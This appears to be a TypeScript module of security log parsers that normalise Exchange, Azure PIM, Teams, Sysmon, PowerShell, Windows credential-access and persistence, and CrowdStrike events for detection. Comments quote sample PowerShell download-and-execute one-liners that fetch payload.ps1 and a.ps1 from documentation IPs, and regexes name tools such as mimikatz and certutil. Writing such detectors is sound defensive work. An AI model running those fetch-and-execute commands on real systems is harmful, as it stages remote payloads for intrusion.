  const recipient = line.match(/\brecipient=([^\s,;]+)/i)?.[1];
  const subject = line.match(/\bsubject=([^;]+?)(?:;|$)/i)?.[1]?.trim();
  const ruleName = line.match(/\brule(?:_name)?=([^\s,;]+)/i)?.[1];
  const action = line.match(/\baction=([^\s,;]+)/i)?.[1];
  if (!sender && !evtType) return null;
  const isBlocked = /block|reject|quarantine|deny/i.test(action ?? evtType ?? "");
  return {
    timestamp: new Date(),
    source: "exchange-online",
    level: isBlocked ? "warn" : "info",
    category: "email",
    message: `Exchange Online: ${evtType ?? "event"} from=${sender ?? "?"} to=${recipient ?? "?"} rule="${ruleName ?? "?"}" action=${action ?? "?"}${subject ? " subject=" + subject.slice(0, 40) : ""}`,
    // This is a transport-RULE verdict — it carries rule= and blocks, rejects or
    // quarantines — so the message it fires on is one the org refused, and its
    // sender is the counterparty. The recipient is the tenant's mailbox, and it
    // was already being extracted and printed before being dropped here.
    user: safeUser(recipient ?? sender),
    ...(sender ? { fields: { senderAddress: String(sender).slice(0, 320) } } : {}),
    action: action,
    rawLine: line,
    parserUsed: "parseExchangeOnlineSyslog",
  };
}

// Azure AD Privileged Identity Management (PIM) syslog
//   AzureAD-PIM: category=RoleManagement operation=Add member eligible user=... role=... requestor=...
export function parseAzureADPIMSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:azure.*pim|pim.*azure|privileged.*identity|AzurePIM)\b/i.test(line)) return null;
  const operation = line.match(/\boperation=([^\s,;]+)/i)?.[1];
  const user = line.match(/\buser=([^\s,;]+)/i)?.[1];
  const role = line.match(/\brole=([^\s,;]+)/i)?.[1];
  const requestor = line.match(/\brequestor=([^\s,;]+)/i)?.[1];
  const justification = line.match(/\bjustification=([^;]+?)(?:;|$)/i)?.[1]?.trim();
  if (!operation && !role) return null;
  const isRisky = /add|assign|activate|eligible/i.test(operation ?? "");
  return {
    timestamp: new Date(),
    source: "azure-ad-pim",
    level: isRisky ? "warn" : "info",
    category: "identity",
    message: `Azure PIM: ${operation ?? "event"} role="${role ?? "?"}" user=${user ?? "?"} requestor=${requestor ?? "?"}${justification ? " justification=" + justification.slice(0, 40) : ""}`,
    user: safeUser(user),
    rawLine: line,
    parserUsed: "parseAzureADPIMSyslog",
  };
}

// Microsoft Teams audit syslog
//   MicrosoftTeams: operation=MemberAdded team=... user=... initiator=... channel=...
export function parseMSTeamsSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:microsoft.teams|MicrosoftTeams|MSTeams)\b/i.test(line)) return null;
  const operation = line.match(/\boperation=([^\s,;]+)/i)?.[1];
  const team = line.match(/\bteam=([^\s,;]+)/i)?.[1];
  const user = line.match(/\buser=([^\s,;]+)/i)?.[1];
  const initiator = line.match(/\binitiator=([^\s,;]+)/i)?.[1];
  const channel = line.match(/\bchannel=([^\s,;]+)/i)?.[1];
  if (!operation && !team) return null;
  const isRisky = /delete|remove|external|guest|sharelink|export/i.test(operation ?? "");
  return {
    timestamp: new Date(),
    source: "ms-teams",
    level: isRisky ? "warn" : "info",
    category: "cloud",
    message: `Teams: ${operation ?? "event"} team=${team ?? "?"} user=${user ?? initiator ?? "?"} channel=${channel ?? "?"}`,
    user: safeUser(user ?? initiator),
    rawLine: line,
    parserUsed: "parseMSTeamsSyslog",
  };
}

// ── Batch 43 — Windows Security Telemetry, Sysmon, PowerShell, WMI, Lateral Movement ─────

// Sysmon enhanced syslog (enriched beyond basic parseSysmon)
//   Sysmon: EventID=1 ProcessCreate Image=C:\Windows\System32\cmd.exe CommandLine=... ParentImage=... User=... Hashes=SHA256=...
export function parseSysmonEnhanced(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bSysmon\b/i.test(line)) return null;
  const eid = line.match(/\bEventID[=:\s]+(\d+)/i)?.[1];
  if (!eid) return null;
  // Only handle Sysmon-specific EIDs not handled by the base parseSysmon
  if (!["1","2","3","5","6","7","8","9","10","11","12","13","14","15","17","18","19","20","21","22","23","25","26"].includes(eid)) return null;
  const image = line.match(/\bImage[=:\s]+([^\s,;]+)/i)?.[1];
  const cmdLine = line.match(/\bCommandLine[=:\s]+(.*?)(?:\s+ParentI|;|$)/i)?.[1]?.trim();
  const parent = line.match(/\bParentImage[=:\s]+([^\s,;]+)/i)?.[1];
  const user = line.match(/\bUser[=:\s]+([^\s,;]+)/i)?.[1];
  const hashes = line.match(/\bHashes[=:\s]+([^\s,;]+)/i)?.[1];
  const targetObj = line.match(/\bTargetObject[=:\s]+([^\s,;]+)/i)?.[1];
  const destIp = line.match(/\bDestinationIp[=:\s]+([^\s,;]+)/i)?.[1];
  const destPort = line.match(/\bDestinationPort[=:\s]+([^\s,;]+)/i)?.[1];
  const sysmonEventMap: Record<string, { desc: string; level: "error" | "warn" | "info" }> = {
    "1": { desc: "Process Create", level: "info" },
    "2": { desc: "File creation time changed", level: "warn" },
    "3": { desc: "Network connection", level: "info" },
    "5": { desc: "Process terminated", level: "info" },
    "6": { desc: "Driver loaded", level: "warn" },
    "7": { desc: "Image loaded", level: "info" },
    "8": { desc: "CreateRemoteThread", level: "error" },
    "9": { desc: "RawAccessRead", level: "warn" },
    "10": { desc: "ProcessAccess (credential theft)", level: "error" },
    "11": { desc: "FileCreate", level: "info" },
    "12": { desc: "RegistryEvent (Create/Delete)", level: "warn" },
    "13": { desc: "RegistryEvent (Value Set)", level: "warn" },
    "14": { desc: "RegistryEvent (Key Rename)", level: "warn" },
    "15": { desc: "FileCreateStreamHash (ADS)", level: "warn" },
    "17": { desc: "Pipe Created", level: "warn" },
    "18": { desc: "Pipe Connected", level: "warn" },
    "19": { desc: "WmiEvent (Filter)", level: "error" },
    "20": { desc: "WmiEvent (Consumer)", level: "error" },
    "21": { desc: "WmiEvent (Subscription)", level: "error" },
    "22": { desc: "DNS Query", level: "info" },
    "23": { desc: "File Delete (Archived)", level: "warn" },
    "25": { desc: "Process Tampering", level: "error" },
    "26": { desc: "File Delete Detected", level: "warn" },
  };
  const evtInfo = sysmonEventMap[eid] ?? { desc: `Sysmon Event ${eid}`, level: "info" as const };
  const isShell = /cmd\.exe|powershell|wscript|cscript|mshta|regsvr32|rundll32|schtasks|bitsadmin/i.test(image ?? "");
  return {
    timestamp: new Date(),
    source: "sysmon",
    level: isShell && ["1","3"].includes(eid) ? "warn" : evtInfo.level,
    category: "endpoint",
    message: `Sysmon [${eid}] ${evtInfo.desc}: ${image ?? targetObj ?? destIp ?? "?"} user=${user ?? "?"}${destIp ? " dst=" + destIp + ":" + (destPort ?? "?") : ""}${parent ? " parent=" + parent.split("\\").pop() : ""}`,
    user: safeUser(user),
    destinationIp: safeIp(destIp),
    rawLine: line,
    parserUsed: "parseSysmonEnhanced",
  };
}

// Windows PowerShell Operational event syslog (EID 4103/4104/4105/4106)
//   PowerShell: EventID=4104 Path=... ScriptBlockText=... UserName=... HostName=...
export function parseWindowsPowerShellEvent(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bPowerShell\b/i.test(line) && !/\bPSEventLog\b/i.test(line)) return null;
  // EVTX/WEF exports carry the id and the payload as XML elements, not key=value.
  // Matching only the key=value form meant the XML shape — which is what Windows
  // Event Forwarding actually ships — never reached this parser, so the
  // deobfuscated script body was dropped for the most common transport.
  const eid = line.match(/\bEventID[=:\s]+(\d+)/i)?.[1]
           ?? line.match(/<EventID>(\d+)<\/EventID>/)?.[1];
  if (!["4103","4104","4105","4106","600"].includes(eid ?? "")) return null;
  // The XML branch is already delimited by </Data>. The key=value branch used to
  // stop at the first `;` — see _kvFreeText above for what that cost on a
  // `$ErrorActionPreference='SilentlyContinue'; IEX …DownloadString(…)` block.
  const scriptText = line.match(/<Data\s+Name=["']ScriptBlockText["']>([\s\S]*?)<\/Data>/i)?.[1]?.trim()
    ?? _kvFreeText(line, "ScriptBlockText", _WIN_KV_NEXT_FIELD);
  const path = line.match(/<Data\s+Name=["'](?:Path|ScriptName)["']>([^<]+)<\/Data>/i)?.[1]
    ?? line.match(/\bPath[=:\s]+([^\s,;]+)/i)?.[1];
  // A real 4104 has NO user in EventData: its <Data Name=> set is exactly
  // MessageNumber / MessageTotal / ScriptBlockText / ScriptBlockId / Path. The
  // principal lives in the <System> envelope as <Security UserID="S-1-5-21-…"/>,
  // so reading only the EventData names attributed every genuine XML script
  // block to nobody — every 4104 arrived with user=? and no per-principal
  // aggregation, which is the field the "who ran the obfuscated block" rules
  // and the analyst timeline both key on. The UserName= form is kept for the
  // NXLog/agent renderings that do synthesize one.
  const user = line.match(/<Data\s+Name=["'](?:UserId|User)["']>([^<]+)<\/Data>/i)?.[1]
    ?? line.match(/\b(?:UserName|User)[=:\s]+([^\s,;]+)/i)?.[1]
    ?? line.match(/<Security\s+UserID=["']([^"']+)["']/i)?.[1];
  const hostName = line.match(/<Computer>([^<]+)<\/Computer>/i)?.[1]
    ?? line.match(/\b(?:HostName|Computer)[=:\s]+([^\s,;]+)/i)?.[1];
  const psTime = line.match(/<TimeCreated SystemTime=['"]([^'"]+)['"]/)?.[1]
    ?? line.match(/\bTimeCreated[=:\s]+(\S+)/i)?.[1];
  if (!scriptText && !path) return null;
  // Score the SCRIPT, not whatever the capture boundary absorbed — see
  // _kvScoringText. The XML branch is already delimited by </Data>, so this is a
  // no-op there and only bounds the key=value rendering.
  const isSuspicious = /invoke-expression|iex\s*\(|downloadstring|webclient|base64|encodedcommand|bypass|hidden|noprofile|amsiutils|mimikatz/i
    .test(_kvScoringText(scriptText, _WIN_KV_NEXT_FIELD) || path || "");
  // The rendered message is a DISPLAY string and is deliberately bounded — but
  // parseLogLine's post-parse IOC sweep reads `message`, so what it actually
  // scanned was the 60-character CUT of the script block. The corpus 4104
  // `IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/payload.ps1')`
  // emitted `url:http://203.0....` — a URL that exists nowhere — so threat-intel
  // matching and URL/domain correlation keyed on a fabricated indicator. Sweep
  // the UNTRUNCATED rendering instead and hand the result over explicitly:
  // parseLogLine skips its own message sweep when `iocs` is already set, which
  // is what keeps the cut a presentation concern only. The header is included so
  // nothing the old message-based sweep could find (a UPN in `user`, a hash in
  // `path`) is lost. `_iocSweepText` bounds what the sweep sees at a
  // token-safe boundary — see its comment for the cost this trades against.
  // `user=?` was emitted whenever the record carried no principal at all — a
  // key asserted with no value, which reads as an extraction failure rather
  // than an absent field and matches any message search for `user=`. Omit the
  // segment instead; the sibling 4104 renderer in pack15 already does.
  const psHeader = `PowerShell [EID ${eid}]: ${isSuspicious ? "SUSPICIOUS " : ""}${path ?? "script block"}${user ? ` user=${user}` : ""}`;
  const psIocs = _extractIOCsFromMessage(scriptText ? `${psHeader} script=${_iocSweepText(scriptText)}` : psHeader);
  return {
    // Stamping new Date() discarded the real event time, so a replayed or spooled
    // backlog looked like it all happened at ingest.
    timestamp: psTime && !isNaN(vendorTime(psTime).getTime()) ? vendorTime(psTime) : new Date(),
    source: "powershell",
    level: isSuspicious ? "error" : eid === "4104" ? "warn" : "info",
    category: "endpoint",
    // The trailing "..." was unconditional, so a complete `Get-Process` block
    // rendered as `script=Get-Process...` and neither an analyst nor an exact
    // message search could tell a whole body from a cut one. Mark the cut only
    // when there was one.
    message: `${psHeader}${scriptText ? " script=" + scriptText.slice(0, 60) + (scriptText.length > 60 ? "..." : "") : ""}`,
    user: safeUser(user),
    hostname: hostName,
    iocs: psIocs,
    // The cut above is presentation; the body itself is the evidence. Keep the
    // whole block in a bounded dedicated field so a full-script rule and an
    // analyst reading the record reach it without re-parsing rawLine. 2000 is
    // the largest captured-text bound in this codebase (pack01's CEF
    // message/rawLine) and holds any real stager one-liner; parseLogLine
    // already caps the line at _MAX_PARSE_BYTES = 16 KB, so this only bounds
    // the pathological minified-payload case.
    ...(scriptText ? { fields: { scriptBlock: scriptText.slice(0, 2000) } } : {}),
    rawLine: line,
    parserUsed: "parseWindowsPowerShellEvent",
  };
}

// Windows lateral movement detection syslog (composite: 4648 + 4624 logon type 3 + net use)
//   Pattern: EventID=4648 TargetServerName=... TargetUserName=... SubjectUserName=... IpAddress=...
export function parseWindowsLateralMovement(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  const eid = line.match(/\bEventID[=:\s]+(\d+)/i)?.[1];
  if (!["4648","4624","4768","4769"].includes(eid ?? "")) return null;
  const logonType = line.match(/\bLogonType[=:\s]+(\d+)/i)?.[1];
  // 4648 = explicit creds (lateral), 4624 type 3 = network logon, type 10 = RemoteInteractive (RDP)
  if (eid === "4624" && !["3","9","10"].includes(logonType ?? "")) return null;
  const targetUser = line.match(/\bTargetUserName[=:\s]+([^\s,;]+)/i)?.[1];
  const targetDomain = line.match(/\bTargetDomainName[=:\s]+([^\s,;]+)/i)?.[1];
  const subjectUser = line.match(/\bSubjectUserName[=:\s]+([^\s,;]+)/i)?.[1];
  const srcIp = line.match(/\b(?:IpAddress|WorkstationName)[=:\s]+([^\s,;$-]+)/i)?.[1];
  const targetServer = line.match(/\bTargetServer(?:Name)?[=:\s]+([^\s,;]+)/i)?.[1];
  const authPkg = line.match(/\bAuthenticationPackageName[=:\s]+([^\s,;]+)/i)?.[1];
  if (!targetUser && !subjectUser) return null;
  const user = targetDomain && targetUser ? `${targetDomain}\\${targetUser}` : targetUser;
  const logonTypeDesc: Record<string, string> = {
    "2": "interactive", "3": "network", "4": "batch", "5": "service",
    "7": "unlock", "8": "networkCleartext", "9": "newCredentials", "10": "remoteInteractive", "11": "cachedInteractive",
  };
  return {
    timestamp: new Date(),
    source: "windows-security",
    level: eid === "4648" || logonType === "9" ? "warn" : "info",
    category: "lateral_movement",
    message: `Windows [EID ${eid}] ${WIN_EVENT_MAP[eid ?? ""]?.desc ?? "logon"} user=${user ?? "?"} from=${srcIp ?? "?"} to=${targetServer ?? "?"} logonType=${logonType ? (logonTypeDesc[logonType] ?? logonType) : "?"} pkg=${authPkg ?? "?"}`,
    user: safeUser(user),
    sourceIp: safeIp(srcIp),
    rawLine: line,
    parserUsed: "parseWindowsLateralMovement",
  };
}

// Windows credential access events syslog (LSASS, SAM, vault, mimikatz indicators)
//   Sysmon EID 10 (ProcessAccess lsass) or EventID=4661 (SAM access)
export function parseWindowsCredentialAccess(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  // EVTX XML renders the id as `<EventID>4662</EventID>`, which `EventID[=:\s]`
  // cannot match — so on the XML shape this specialist declined and the generic
  // Windows handler claimed the event, losing the DCSync determination below.
  const eid = line.match(/\bEventID[=:\s]+(\d+)/i)?.[1]
    ?? line.match(/<EventID(?:\s[^>]*)?>(\d+)<\/EventID>/i)?.[1];
  // Only the high-confidence credential-THEFT events: Sysmon 10 (LSASS handle),
  // 4661/4662 (SAM handle / DCSync replication rights). The routine credential-
  // READ events 5379/5381/5382 are left to the generic parser + WIN_EVENT_MAP,
  // which classify them warn with their specific descriptions — hardcoding error
  // and a generic message here inflated severity and lost event semantics.
  if (!["10","4661","4662"].includes(eid ?? "")) return null;
  const targetImage = line.match(/\bTargetImage[=:\s]+([^\s,;]+)/i)?.[1];
  const isLsass = /lsass/i.test(targetImage ?? line);
  const isSam = /(?:SAM|security\.hive|ntds\.dit)/i.test(line);
  if (eid === "10" && !isLsass) return null;
  const sourceImg = line.match(/<Data\s+Name=["']SourceImage["']>([^<]+)<\/Data>/i)?.[1]
    ?? line.match(/\bSourceImage[=:\s]+([^\s,;]+)/i)?.[1];
  const grantedAccess = line.match(/<Data\s+Name=["']GrantedAccess["']>([^<]+)<\/Data>/i)?.[1]
    ?? line.match(/\bGrantedAccess[=:\s]+([^\s,;]+)/i)?.[1];
  const user = line.match(/<Data\s+Name=["'](?:SubjectUserName|TargetUserName)["']>([^<]+)<\/Data>/i)?.[1]
    ?? line.match(/\b(?:UserName|SubjectUserName|AccountName)[=:\s]+([^\s,;]+)/i)?.[1]
    // The HUMAN-READABLE Windows rendering (Snare, NXLog text mode) writes
    // "Account Name:" with a SPACE, which the compound-token alternatives above
    // cannot match — so a 4662 forwarded as text reported `user=?` and the alert
    // for the single highest-fidelity AD credential-theft detection could not
    // name who ran it. First occurrence is the Subject, i.e. the actor.
    ?? line.match(/\bAccount\s+Name[=:\s]+([^\s,;]+)/i)?.[1];
  const hostname = line.match(/<Computer>([^<]+)<\/Computer>/i)?.[1]
    ?? line.match(/\b(?:Computer|ComputerName)[=:\s]+([^\s,;]+)/i)?.[1];
  const credTime = line.match(/<TimeCreated SystemTime=['"]([^'"]+)['"]/)?.[1]
    ?? line.match(/\bTimeCreated[=:\s]+(\S+)/i)?.[1];
  // 4662 names the extended right by GUID in Properties, and those three GUIDs are
  // DS-Replication-Get-Changes / -All / -In-Filtered-Set — a domain controller
  // replication pull, i.e. DCSync. Without surfacing them a 4662 is indistinguishable
  // from routine directory access and the single highest-fidelity AD credential-theft
  // detection cannot fire at all.
  const props = line.match(/<Data\s+Name=["']Properties["']>([\s\S]*?)<\/Data>/i)?.[1]
    ?? line.match(/\bProperties[=:\s]+([^\s;]+)/i)?.[1];
  const objectType = line.match(/<Data\s+Name=["']ObjectType["']>([^<]+)<\/Data>/i)?.[1]
    ?? line.match(/\bObjectType[=:\s]+([^\s,;]+)/i)?.[1];
  const DCSYNC_GUIDS = /1131f6aa-9c07-11d1-f79f-00c04fc2dcd2|1131f6ad-9c07-11d1-f79f-00c04fc2dcd2|89e95b76-444d-4c62-991a-0facbeda640c/i;
  // Testing the GUIDs against the extracted `props` FIELD never worked on any
  // real rendering. Windows writes `Properties: Control Access {guid}` — a value
  // WITH SPACES — and the key=value fallback above captures `[^\s;]+`, so `props`
  // was the single word "Control" and this flag was false for every 4662 ever
  // ingested. The message said "credential access", the same text a routine
  // directory read produces, on the one event that proves a domain-wide
  // credential pull.
  //
  // These three GUIDs are globally unique extended-right ids, so their presence
  // ANYWHERE in a 4662 is the determination — no field boundary to get wrong
  // across the text, key=value and XML renderings, which all delimit differently.
  const isDcSync = eid === "4662" && DCSYNC_GUIDS.test(line);
  return {
    timestamp: credTime && !isNaN(vendorTime(credTime).getTime()) ? vendorTime(credTime) : new Date(),
    // `source` is the PRODUCT column: 22 shipped rules read it, and every
    // per-vendor aggregation groups by it. Preferring the machine name gave
    // every endpoint its own source, so the column stopped identifying the
    // product and no source-keyed rule could match. The `?? "windows-security"` fallback
    // already said what belongs here. The host is emitted as `hostname`.
    source: "windows-security",
    level: "error",
    category: "credential_access",
    message: `Windows CredAccess [EID ${eid}]: ${
      isDcSync ? "DCSYNC directory replication" : isLsass ? "LSASS access" : isSam ? "SAM access" : "credential access"
    } source=${sourceImg?.split("\\").pop() ?? "?"} grantedAccess=${grantedAccess ?? "?"} user=${user ?? "?"}${
      objectType ? ` objectType=${objectType}` : ""}${
      // WHICH replication right was exercised, by name. `properties` alone was the
      // word "Control" (see isDcSync) — true of any Control Access, and so no help
      // in telling a full DCSync (Get-Changes-All) from the filtered variants.
      isDcSync ? ` right=${[
        [/1131f6aa-9c07-11d1-f79f-00c04fc2dcd2/i, "DS-Replication-Get-Changes"],
        [/1131f6ad-9c07-11d1-f79f-00c04fc2dcd2/i, "DS-Replication-Get-Changes-All"],
        [/89e95b76-444d-4c62-991a-0facbeda640c/i, "DS-Replication-Get-Changes-In-Filtered-Set"],
      ].filter(([rx]) => (rx as RegExp).test(line)).map(([, n]) => n).join(",")}`
        : (props ? ` properties=${props.slice(0, 120)}` : "")}`,
    user: safeUser(user),
    hostname: hostname,
    rawLine: line,
    parserUsed: "parseWindowsCredentialAccess",
  };
}

// Windows persistence mechanisms syslog (services, scheduled tasks, startup)
//   EventID=4697 (service install), 4698/4702 (scheduled task create/update), 4720 (account create)
export function parseWindowsPersistence(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  const eid = line.match(/\bEventID[=:\s]+(\d+)/i)?.[1];
  if (!["4697","4698","4699","4700","4701","4702","7045","7040"].includes(eid ?? "")) return null;
  const serviceName = line.match(/\bServiceName[=:\s]+([^\s,;]+)/i)?.[1];
  const taskName = _kvqLoose(line, "TaskName");
  // A 7045 ImagePath and a 4698 TaskContent are both free text (a command line
  // and a task-action XML blob), so neither ends at the first `;` — see
  // _kvFreeText above. `ImagePath=%COMSPEC% /c powershell -nop -c "Set-Item x;
  // IEX(…DownloadString('http://203.0.113.9/a.ps1'))"` used to stop at
  // `%COMSPEC% /c powershell -nop -c "Set-Item x`, dropping the download host.
  const imagePath = _kvFreeText(line, String.raw`\b(?:ServiceFileName|ImagePath)`, _WIN_KV_NEXT_FIELD);
  const taskContent = _kvFreeText(line, String.raw`\bTaskContent`, _WIN_KV_NEXT_FIELD);
  const user = line.match(/\b(?:SubjectUserName|AccountName)[=:\s]+([^\s,;]+)/i)?.[1];
  // NXLog's im_msvistalog — the most common Windows log shipper — emits
  // `Hostname`, not `Computer`. Reading only the latter left `hostname` NULL on
  // every Sysmon, logon, process-create, service-install and scheduled-task
  // event from an NXLog-shipped estate. `hostname` is a GROUPING entity: a
  // threshold rule counting per host cannot fill a window whose group key is
  // null, so those rules were enabled and could not fire. The PowerShell 4104
  // parser was given this spelling already; its siblings were not.
  const hostname = line.match(/\b(?:Computer|ComputerName|Hostname)[=:\s]+([^\s,;]+)/i)?.[1];
  if (!serviceName && !taskName) return null;
  const desc = WIN_EVENT_MAP[eid ?? ""]?.desc ?? `Windows Event ${eid}`;
  const isSuspicious = /powershell|cmd\.exe|wscript|cscript|mshta|regsvr32|rundll32|bitsadmin|certutil/i.test(imagePath ?? taskContent ?? "");
  // WHICH shapes actually reach this function is narrower than any earlier
  // revision of this comment admitted, and it decides which of the code below is
  // live. Re-verified on this tree by running each line through parseLogLine:
  //
  //   EventID=7045 ServiceName=EvilSvc ImagePath=…                -> "windows"
  //   MSWinEventLog … EventID=7045 ServiceName=… ImagePath=…      -> "windows"
  //   <134>… EventID=7045 ServiceName=… ImagePath=…               -> "windows"
  //   EventID=7040 ServiceName=WinDefend StartType=disabled       -> "windows"
  //   EventID=4697 ServiceFileName=… SubjectUserName=jdoe         -> "windows"
  //   EventID=4698 TaskName=… SubjectUserName=jdoe TaskContent=…  -> "windows"
  //   EventID=4698 Computer=WS-01 TaskName=… TaskContent=…        -> "windows"
  //   EventID=4698 TaskName=… SubjectDomainName=CORP TaskContent= -> "windows"
  //   realistic NXLog / Snare / WEF-syslog 4698                   -> "windows"
  //   EventID=4698 TaskName=\Updater TaskContent=<Exec>…          -> "parseWindowsPersistence"
  //   EventID=4698 Hostname=WS-01 TaskName=… TaskContent=…        -> "parseWindowsPersistence"
  //
  // `ImagePath`, `ServiceName`, `ServiceFileName`, `Computer=`,
  // `(Target|Subject)UserName`, `(Target|Subject)DomainName`,
  // `Channel=Security` and the `MSWinEventLog`/`im_msvistalog` banners are all
  // WIN_PROVENANCE markers (pack01-cef.ts), and parseWindowsEventLog is
  // dispatched thousands of lines earlier in the chain on
  // EventID + WIN_PROVENANCE. `TaskName`, `TaskContent` and bare `Hostname=`
  // are not markers. So the only line that reaches this function is a
  // 4698/4699/4700/4701/4702 carrying `TaskName=` and not one marker — and
  // Security 4698 has `SubjectUserName` among its mandatory fields, so no real
  // shipper emits that line. In production this parser is unreached: the
  // `taskContent` sweep, the `fields.commandLine` and the `task=` message
  // addition below are correct on the two shapes above and reached only by them.
  //
  // The 7045 half of the gap is CLOSED, just not here. parseWindowsEventLog now
  // lifts ImagePath/ServiceFileName into `commandLine` and sweeps it, so
  // `EventID=7045 ServiceName=EvilSvc ImagePath=%COMSPEC% /c powershell …
  // DownloadString('http://203.0.113.9/a.ps1')` — the canonical Cobalt Strike /
  // PsExec service install, T1543.003 — arrives as parserUsed "windows" with
  // `iocs=["url:http://203.0.113.9/a.ps1"]` and `fields.commandLine` set
  // (verified on this tree).
  //
  // The 4698 half is still OPEN and cannot be closed from this file. On a
  // realistic 4698 parseWindowsEventLog pushes only `taskName`; it never reads
  // `TaskContent`, and its `commandLine` fallback is the service image, so a
  // scheduled task created to stage a payload still arrives with no indicator
  // and no command text — nothing for an analyst to pivot on but rawLine. The
  // live path needs ONE of these two, both outside this file:
  //   1. register this function in `WIN_SPECIALIST` (pack01-cef.ts) for
  //      4697/4698/4699/4700/4701/4702/7040/7045, the same hand-off 4104 and
  //      4662 already get; or
  //   2. teach parseWindowsEventLog to read `TaskContent` into `commandLine` and
  //      sweep it exactly as it already sweeps the service image.
  // Option 1 also makes the `imagePath` handling below live for 7045/4697.
  //
  // The blob this function sweeps is the task's own action —
  // `<Command>powershell.exe</Command><Arguments>-nop -c "IEX(…DownloadString(
  // 'http://…'))"</Arguments>` — i.e. exactly where a 4698 persistence entry
  // hides its download.
  const persistPayload = [imagePath, taskContent].filter(Boolean).join(" ");
  const persistHeader = `Windows [EID ${eid}] ${desc}: ${serviceName ?? taskName ?? "?"} user=${user ?? "?"}`;
  const persistIocs = _extractIOCsFromMessage(
    persistPayload ? `${persistHeader} path=${_iocSweepText(persistPayload)}` : persistHeader);
  return {
    timestamp: new Date(),
    source: "windows-security",
    level: isSuspicious ? "error" : "warn",
    category: "persistence",
    message: `${persistHeader}${imagePath ? " path=" + imagePath.slice(0, 60) : ""}${
      taskContent ? " task=" + taskContent.slice(0, 60) : ""}`,
    user: safeUser(user),
    hostname: hostname,
    iocs: persistIocs,
    // The 60-character cuts above are display. `ImagePath`/`ServiceFileName`/
    // `TaskContent` are in none of _extractDetectionFields' key lists, so
    // without this the command the service or task was created to run survived
    // nowhere structured — a LOLBin rule keyed on commandLine saw nothing for
    // the persistence events, which are the ones it most wants. 500 matches the
    // shared extractor's own ceiling for this key.
    ...(imagePath || taskContent
      ? { fields: { commandLine: (imagePath ?? taskContent!).slice(0, 500) } }
      : {}),
    rawLine: line,
    parserUsed: "parseWindowsPersistence",
  };
}

// ── Batch 42 — Deep Endpoint Security: CrowdStrike, Palo XDR, McAfee/Trellix, Defender ──

// CrowdStrike Falcon Device Control syslog
//   CrowdStrikeFalconDeviceControl: DeviceId=... Policy=... USBVendorId=... ProductId=... Action=allowed|blocked
export function parseCrowdStrikeDeviceControl(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bcrowdstrike\b/i.test(line) && !/\bFalconDeviceControl\b/.test(line)) return null;
  if (!/\b(?:USB|DeviceControl|device.control)\b/i.test(line)) return null;
  const deviceId = line.match(/\bDeviceId=([^\s,;]+)/i)?.[1];
  const policy = _kvq(line, "Policy");
  const usbVendor = line.match(/\bUSBVendorId=([^\s,;]+)/i)?.[1];
  const productId = line.match(/\bProductId=([^\s,;]+)/i)?.[1];
  const action = line.match(/\bAction=([^\s,;]+)/i)?.[1];
  const hostname = line.match(/\b(?:ComputerName|Hostname)=([^\s,;]+)/i)?.[1];
  const user = line.match(/\b(?:UserName|UserPrincipalName)=([^\s,;]+)/i)?.[1];
  if (!deviceId && !usbVendor) return null;
  return {
    timestamp: new Date(),
    source: "crowdstrike-device-control",
    level: action === "blocked" ? "warn" : "info",
    category: "endpoint",
    message: `CrowdStrike Device Control: ${action ?? "event"} USB VendorId=${usbVendor ?? "?"} ProductId=${productId ?? "?"} policy=${policy ?? "?"} host=${hostname ?? "?"}`,
    user: safeUser(user),
    hostname: hostname,
    action: action,
    rawLine: line,
    parserUsed: "parseCrowdStrikeDeviceControl",
  };
}

// CrowdStrike Falcon Real Time Response (RTR) syslog
//   CrowdStrikeRTR: SessionId=... SessionType=... CommandName=... CommandLine=... Operator=... Status=...
export function parseCrowdStrikeRTR(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:crowdstrike|falcon)\b/i.test(line)) return null;
  if (!/\b(?:RTR|RealTimeResponse|real.time.response|SessionId=)\b/i.test(line)) return null;
  const sessionId = line.match(/\bSessionId=([^\s,;]+)/i)?.[1];
  const cmdName = line.match(/\bCommandName=([^\s,;]+)/i)?.[1];
  const cmdLine = line.match(/\bCommandLine=([^;]+?)(?:;|$)/i)?.[1]?.trim();
  const operator = line.match(/\bOperator(?:Name)?=([^\s,;]+)/i)?.[1];
  const status = line.match(/\bStatus=([^\s,;]+)/i)?.[1];
  const hostname = line.match(/\b(?:HostName|ComputerName|Hostname)=([^\s,;]+)/i)?.[1];
  if (!sessionId && !cmdName) return null;
  return {
    timestamp: new Date(),
    source: "crowdstrike-rtr",
    level: "warn",
    category: "endpoint",
    message: `CrowdStrike RTR: ${cmdName ?? "command"} on ${hostname ?? "?"} by ${operator ?? "?"} status=${status ?? "?"}${cmdLine ? " cmd=" + cmdLine.slice(0, 80) : ""}`,
    user: safeUser(operator),
    hostname: hostname,
    rawLine: line,
    parserUsed: "parseCrowdStrikeRTR",
  };
}

// CrowdStrike Falcon OverWatch managed threat hunting syslog
//   CrowdStrikeOverWatch: ActivityType=... ThreatName=... Severity=... Hostname=... TacticName=... TechniqueName=...
export function parseCrowdStrikeOverWatch(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:crowdstrike|falcon)\b/i.test(line)) return null;
  if (!/\b(?:OverWatch|overwatch|ThreatName=|ActivityType=)\b/i.test(line)) return null;
  const activity = line.match(/\bActivityType=([^\s,;]+)/i)?.[1];
  const threat = line.match(/\bThreatName=([^\s,;]+)/i)?.[1];
  const severity = line.match(/\bSeverity=([^\s,;]+)/i)?.[1];
  const hostname = line.match(/\b(?:Hostname|ComputerName)=([^\s,;]+)/i)?.[1];
  const tactic = line.match(/\bTacticName=([^\s,;]+)/i)?.[1];
  const technique = line.match(/\bTechniqueName=([^\s,;]+)/i)?.[1];
  if (!activity && !threat) return null;
  const sevMap: Record<string, "error" | "warn" | "info"> = {
    critical: "error", high: "error", medium: "warn", low: "info", informational: "info",
  };
  return {
    timestamp: new Date(),
    source: "crowdstrike-overwatch",
